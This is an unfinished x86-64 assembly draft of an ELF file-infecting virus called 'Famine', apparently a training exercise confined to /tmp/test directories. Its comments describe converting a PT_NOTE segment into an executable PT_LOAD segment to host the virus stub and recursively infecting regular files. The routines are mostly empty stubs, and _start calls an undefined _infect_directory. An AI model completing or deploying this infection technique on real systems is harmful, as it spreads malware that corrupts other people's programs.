BITS 64

; ============================================================
; SYSCALLS — every one of these is used somewhere in Famine
; ============================================================
%define SYS_open            2
%define SYS_close           3
%define SYS_lseek           8
%define SYS_mmap            9
%define SYS_munmap          11
%define SYS_msync           26
%define SYS_exit            60
%define SYS_ftruncate       77
%define SYS_getdents64      217

; ============================================================
; OPEN FLAGS
; ============================================================
%define O_RDONLY            0
%define O_RDWR              2
%define O_DIRECTORY         0x10000      ; required for opening dirs

; ============================================================
; LSEEK WHENCE
; ============================================================
%define SEEK_SET            0
%define SEEK_END            2

; ============================================================
; MMAP FLAGS
; ============================================================
%define PROT_R              1            ; inspection phase (read-only map)
%define PROT_RW             3            ; write phase (R|W)
%define MAP_SHARED          1            ; changes hit disk
%define MAP_PRIVATE         2            ; changes stay local (inspection)
%define MS_SYNC             4

; ============================================================
; ELF64 e_ident offsets + magic
; ============================================================
%define EI_MAG0             0x00
%define EI_MAG1             0x01
%define EI_MAG2             0x02
%define EI_MAG3             0x03
%define EI_CLASS            0x04
%define EI_DATA             0x05

%define ELF_MAGIC_0         0x7F
%define ELF_MAGIC_1         'E'
%define ELF_MAGIC_2         'L'
%define ELF_MAGIC_3         'F'

; ============================================================
; ELF64 header offsets — only the fields valid_file/infect_file read
; ============================================================
%define E_TYPE              0x10         ; ET_EXEC vs ET_DYN
%define E_MACHINE           0x12         ; must be EM_X86_64
%define E_ENTRY             0x18         ; original entry point (OEP)
%define E_PHOFF             0x20         ; program header table offset
%define E_PHENTSIZE         0x36         ; size of one PHDR (56)
%define E_PHNUM             0x38         ; number of PHDRs

; ============================================================
; ELF e_ident values
; ============================================================
%define ELFCLASS64          2
%define ELFDATA2LSB         1
%define EM_X86_64           62
%define ET_EXEC             2            ; non-PIE → bias = 0
%define ET_DYN              3            ; PIE → bias randomized

; ============================================================
; PROGRAM HEADER (Elf64_Phdr) field offsets — 56 bytes each
; ============================================================
%define PH_TYPE             0x00         ; we rewrite this: PT_NOTE → PT_LOAD
%define PH_FLAGS            0x04         ; we rewrite: → PF_R | PF_X
%define PH_OFFSET           0x08         ; we rewrite: → page-aligned old_size
%define PH_VADDR            0x10         ; we rewrite: → new_vaddr
%define PH_PADDR            0x18         ; we rewrite: → same as PH_VADDR
%define PH_FILESZ           0x20         ; we rewrite: → stub_len
%define PH_MEMSZ            0x28         ; we rewrite: → stub_len
%define PH_ALIGN            0x30         ; we rewrite: → PAGE_SIZE
%define PHDR_SIZE           56           ; 0x38, same as E_PHENTSIZE

; ============================================================
; PHDR p_type values we care about
; ============================================================
%define PT_NULL             0
%define PT_LOAD             1
%define PT_NOTE             4

; ============================================================
; PHDR p_flags values
; ============================================================
%define PF_X                1
%define PF_R                4
%define PF_RX               5            ; = PF_R | PF_X, what our stub segment gets

; ============================================================
; linux_dirent64 layout — only the fields we read
; ============================================================
%define D_RECLEN            0x10         ; u16, use to advance entry pointer
%define D_TYPE              0x12         ; u8,  DT_*
%define D_NAME              0x13         ; char[], NUL-terminated

; ============================================================
; d_type values
; ============================================================
%define DT_DIR              4            ; recurse
%define DT_REG              8            ; infect
%define DT_LNK              10           ; skip (avoid symlink loops)

; ============================================================
; SIZES
; ============================================================
%define DIRBUF_SIZE         4096
%define PATHBUF_SIZE        4096
%define PAGE_SIZE           0x1000       ; for (p_vaddr - p_offset) % p_align == 0
%define PAGE_MASK           0xFFF

section .data
    path1        db "/tmp/test", 0
    path2        db "/tmp/test2", 0
    signature    db "Famine version 1.0 (c)oded by Yuuta & beddinoa", 0
    sig_len      equ $ - signature - 1

section .bss
    dirbuf       resb DIRBUF_SIZE
    pathbuf      resb 4096

section .text

_inject_file:
    

_valid_file:


_process_file:


_process_directory:
    push rbp                            ; save the previous dir's stack ptr
    push rbx                            ; save the previous dir's fd
    mov  rbp, rsp                       ; copy the curr stack ptr
    sub  rsp, 32 + 4096                 ; locals + dirbuf on stack
    mov  rax, SYS_open                  ; rax = 2
    mov  rsi, O_RDONLY | O_DIRECTORY    ; rsi = 0x10000
    mov  rdx, 0                         ; rdx = 0
    syscall

    test rax, rax
    js   .done                          ; return if open failed
    
    mov  rbx, rax                       ; save the fd to rbx

.done:
    mov rsp, rbp
    pop rbx
    pop rbp
    ret

global _start

_start:
    push rdx            ; save the rtdl_fini pointer untill the end of the virus

    lea rdi, [rel path1]
    call _infect_directory

    lea rdi, [rel path2]
    call _infect_directory

    pop rdx

    mov rax, SYS_exit
    mov rdi, 0
    syscall
